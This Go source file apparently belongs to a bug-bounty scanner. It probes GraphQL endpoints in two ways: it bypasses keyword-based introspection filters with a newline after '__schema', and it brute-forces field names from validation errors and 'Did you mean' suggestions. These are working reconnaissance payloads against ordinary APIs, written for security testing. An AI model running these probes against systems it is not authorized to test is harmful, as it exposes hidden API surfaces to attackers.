// This file covers "GraphQL Without Introspection": bypassing a naive
// regex-based block on the literal "__schema" keyword, and -- when
// introspection is genuinely disabled -- reconstructing a partial
// schema purely from validation-error text (the same idea as
// clairvoyance/InQL's error-based bruteforcer, scaled down to a bounded
// request budget appropriate for an automated scan rather than a
// dedicated manual engagement).
package graphqlscan

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"regexp"
	"strings"

	"bbtool/internal/rawreq"
)

// bypassIntrospectionQuery inserts a newline right after "__schema" --
// GraphQL itself ignores the whitespace, but a regex filter written to
// block the literal substring "__schema{" or "__schema {" (a single
// space) commonly misses a newline there.
const bypassIntrospectionQuery = "{\"query\":\"query{__schema\\n{queryType{name}}}\"}"

// TestIntrospectionBypass only runs after plain introspection has
// already been confirmed BLOCKED (baselineBlocked=true -- the caller
// already tried graphqlscan.TestIntrospection and got no schema back).
// It retries with a newline inserted right after the `__schema` keyword;
// if THAT succeeds where the plain query didn't, the block is a naive
// keyword filter, not real introspection disablement -- a real bypass,
// not a guess.
func TestIntrospectionBypass(ctx context.Context, endpointURL string) Finding {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpointURL, bytes.NewBufferString(bypassIntrospectionQuery))
	if err != nil {
		return Finding{}
	}
	req.Header.Set("Content-Type", "application/json")
	rawReq := rawreq.Capture(req)
	resp, err := newClient(ctx).Do(req)
	if err != nil {
		return Finding{}
	}
	defer resp.Body.Close()

	var parsed struct {
		Data struct {
			Schema struct {
				QueryType *namedRef `json:"queryType"`
			} `json:"__schema"`
		} `json:"data"`
	}
	if err := json.NewDecoder(resp.Body).Decode(&parsed); err != nil || parsed.Data.Schema.QueryType == nil {
		return Finding{}
	}
	return Finding{
		Title:    "GraphQL introspection block bypassed with a newline after __schema",
		Severity: SeverityMedium, Exploited: true,
		Description: "A plain introspection query was rejected, but inserting a newline right after the `__schema` keyword " +
			"(harmless to GraphQL itself, which ignores whitespace) returned real schema data anyway. The block here is a " +
			"naive keyword/regex filter on the literal substring, not real introspection disablement -- the full schema is " +
			"still enumerable with this trivial rewrite.",
		Evidence: parsed.Data.Schema.QueryType.Name,
		URL:      endpointURL, RawRequest: rawReq,
	}
}

// candidateFieldWords is a compact, generic wordlist of field/query
// names common enough across real-world GraphQL APIs to be worth
// guessing blindly when introspection is fully blocked -- intentionally
// short (bounded request budget for an automated scan), not a full
// clairvoyance-style exhaustive crawl.
var candidateFieldWords = []string{
	"user", "users", "me", "viewer", "account", "accounts", "profile", "profiles",
	"order", "orders", "product", "products", "item", "items", "cart", "customer",
	"customers", "admin", "login", "register", "token", "session", "search",
	"node", "nodes", "post", "posts", "comment", "comments", "message", "messages",
	"payment", "payments", "invoice", "invoices", "settings", "config", "role",
	"roles", "permission", "permissions", "organization", "organizations", "team",
	"teams", "project", "projects", "file", "files", "upload", "notification",
	"notifications", "event", "events", "ticket", "tickets", "subscription",
	"health", "status", "version", "id", "email", "password", "name",
}

const maxSchemaReconWords = 60

var suggestionRe = regexp.MustCompile(`Did you mean "?([A-Za-z0-9_]+)"?\??`)

// fieldDoesNotExistRe matches the general SHAPE of a "this field name
// doesn't exist" validation error across engines, deliberately loose
// (several real engines phrase it differently -- "Cannot query field
// X", "Field X not found on type Y", "Unknown field X") rather than
// requiring an exact field-name capture: what matters is recognizing
// the ERROR CLASS, not extracting the name from it (the name is
// already known -- it's the word this probe just guessed).
var fieldDoesNotExistRe = regexp.MustCompile(`(?i)cannot query field|field .* not found on type|unknown field`)

// ReconstructSchemaFromErrors is only worth trying once introspection is
// confirmed blocked (including the bypass above). For each candidate
// field name from candidateFieldWords (bounded by
// maxSchemaReconWords), it queries the root Query type for that single
// field and reads the validation error: a "Cannot query field ..."
// error with no suggestion means the guess was wrong; a "Did you mean
// ...?" suggestion is fed back as a confirmed real field name (the
// server itself just told us); an error that ISN'T a
// field-doesn't-exist error (e.g. an argument-required error) means the
// field DOES exist and just needs arguments this probe didn't supply.
// This never recurses into nested object types (unlike a full
// clairvoyance-style crawl) -- it's a bounded, single-level probe
// appropriate for an automated scan's request budget.
func ReconstructSchemaFromErrors(ctx context.Context, endpointURL string) Finding {
	discovered := map[string]bool{}
	words := candidateFieldWords
	if len(words) > maxSchemaReconWords {
		words = words[:maxSchemaReconWords]
	}
	var evidence []string
	blanketErrorState := false

	for _, w := range words {
		if ctx.Err() != nil {
			break
		}
		body := fmt.Sprintf(`{"query":"{%s}"}`, w)
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpointURL, bytes.NewBufferString(body))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/json")
		resp, err := newClient(ctx).Do(req)
		if err != nil {
			continue
		}
		raw, err := io.ReadAll(io.LimitReader(resp.Body, 8*1024))
		resp.Body.Close()
		if err != nil {
			continue
		}
		// Require real, parseable JSON carrying a genuine GraphQL
		// response shape (a "data" or "errors" top-level key) before
		// drawing ANY conclusion below -- a bare substring check on raw
		// bytes (the previous approach) would pass for a WAF/CDN block
		// page or a generic error page that happens to contain the
		// literal word "errors" somewhere in prose, then fall through to
		// the "exists, needs argument(s)" branch and misreport a long
		// list of entirely fabricated schema fields the moment the
		// target starts blocking/rate-limiting mid-scan.
		var parsed struct {
			Data   json.RawMessage `json:"data"`
			Errors []struct {
				Message string `json:"message"`
			} `json:"errors"`
		}
		if json.Unmarshal(raw, &parsed) != nil {
			continue // not a real GraphQL JSON response -- nothing to learn
		}
		hasData := len(parsed.Data) > 0
		hasErrors := len(parsed.Errors) > 0
		if !hasData && !hasErrors {
			continue
		}

		// Match against the DECODED message text, not the raw wire JSON
		// -- the raw bytes have backslash-escaped quotes inside the
		// "message" string, which would never match a "Did you mean
		// \"x\"?" pattern written against real quote characters.
		text := string(raw)
		for _, e := range parsed.Errors {
			text += "\n" + e.Message
		}

		if hasData && !hasErrors {
			// The field resolved outright with no arguments needed.
			if !discovered[w] {
				discovered[w] = true
				evidence = append(evidence, w+" (resolves directly)")
			}
			continue
		}
		if fieldDoesNotExistRe.MatchString(text) {
			// A genuine "field doesn't exist" error for THIS guess -- but
			// if the server suggests a real name in the same error,
			// that's still a confirmed, different field name.
			if sm := suggestionRe.FindStringSubmatch(text); sm != nil && !discovered[sm[1]] {
				discovered[sm[1]] = true
				evidence = append(evidence, sm[1]+" (suggested via \"Did you mean\")")
			}
			continue
		}
		// An error present, but NOT shaped like "this field doesn't
		// exist" (e.g. "argument X of type Y is required") means the
		// field name itself was accepted by the validator -- UNLESS the
		// target has fallen into a blanket/generic error state (a rate
		// limit or WAF rule tripped by this loop's own ~60 rapid-fire
		// guesses), which would make every remaining guess hit this same
		// catch-all shape regardless of whether the field is real. Once
		// latched, skip the catch-all entirely for the rest of the run
		// rather than keep re-probing (the state is unlikely to clear
		// mid-scan, and re-checking every guess would just double the
		// request count for no benefit).
		if blanketErrorState {
			continue
		}
		if freshControlHitsCatchAll(ctx, endpointURL) {
			blanketErrorState = true
			continue
		}
		if !discovered[w] {
			discovered[w] = true
			evidence = append(evidence, w+" (exists, needs argument(s))")
		}
	}

	if len(evidence) == 0 {
		return Finding{}
	}
	if blanketErrorState {
		evidence = append(evidence, "(stopped early: target entered a generic/blanket error state mid-scan, likely a "+
			"rate limit or WAF rule triggered by this probe's own repeated requests -- remaining guesses were not "+
			"classified via the catch-all \"exists, needs argument(s)\" rule to avoid false positives)")
	}
	return Finding{
		Title:    "Partial GraphQL schema reconstructed without introspection",
		Severity: SeverityLow, Exploited: true,
		Description: fmt.Sprintf("With introspection blocked, guessing %d common field names against the root Query type and "+
			"reading the validation error text for each (a genuine \"Did you mean ...?\" suggestion, or an error shape that "+
			"implies the field name itself was valid) confirmed %d real field name(s) exist on this schema -- the same "+
			"error-based technique tools like clairvoyance and InQL's schema bruteforcer use, scaled down to a bounded "+
			"wordlist here. A dedicated run with a larger wordlist would very likely recover significantly more.",
			len(words), len(evidence)),
		Evidence: strings.Join(evidence, ", "),
		URL:      endpointURL,
	}
}

// freshControlHitsCatchAll probes a guaranteed-nonexistent field name
// (a fresh random suffix each call, so it can never coincide with a
// real schema field or get cached) and reports whether IT ALSO falls
// into the same catch-all "exists, needs argument(s)" shape a real
// classification would use. A guaranteed-fake field name should always
// produce a genuine field-doesn't-exist error; if it instead produces
// the same generic/ambiguous error shape as a real guess just did,
// that's a strong signal the target has entered a blanket error state
// (rate limit, WAF, transient failure) rather than that every remaining
// guessed word happens to be a real field. Mirrors the same
// fresh-per-attempt negative-control pattern already used in
// sqliauthbypass.TestLoginBypass's freshControlHasForm, adapted to
// GraphQL's JSON error-response shape.
func freshControlHitsCatchAll(ctx context.Context, endpointURL string) bool {
	b := make([]byte, 4)
	_, _ = rand.Read(b)
	controlWord := "bbtoolnonexistentfield" + hex.EncodeToString(b)

	body := fmt.Sprintf(`{"query":"{%s}"}`, controlWord)
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpointURL, bytes.NewBufferString(body))
	if err != nil {
		return false
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := newClient(ctx).Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 8*1024))
	if err != nil {
		return false
	}

	var parsed struct {
		Data   json.RawMessage `json:"data"`
		Errors []struct {
			Message string `json:"message"`
		} `json:"errors"`
	}
	if json.Unmarshal(raw, &parsed) != nil {
		return false // not even a parseable GraphQL response -- can't use this as a control signal
	}
	if len(parsed.Data) > 0 && len(parsed.Errors) == 0 {
		return false // the fake field somehow "resolved" -- unrelated anomaly, not a blanket-error signal
	}
	if len(parsed.Errors) == 0 {
		return false
	}

	text := string(raw)
	for _, e := range parsed.Errors {
		text += "\n" + e.Message
	}
	return !fieldDoesNotExistRe.MatchString(text)
}
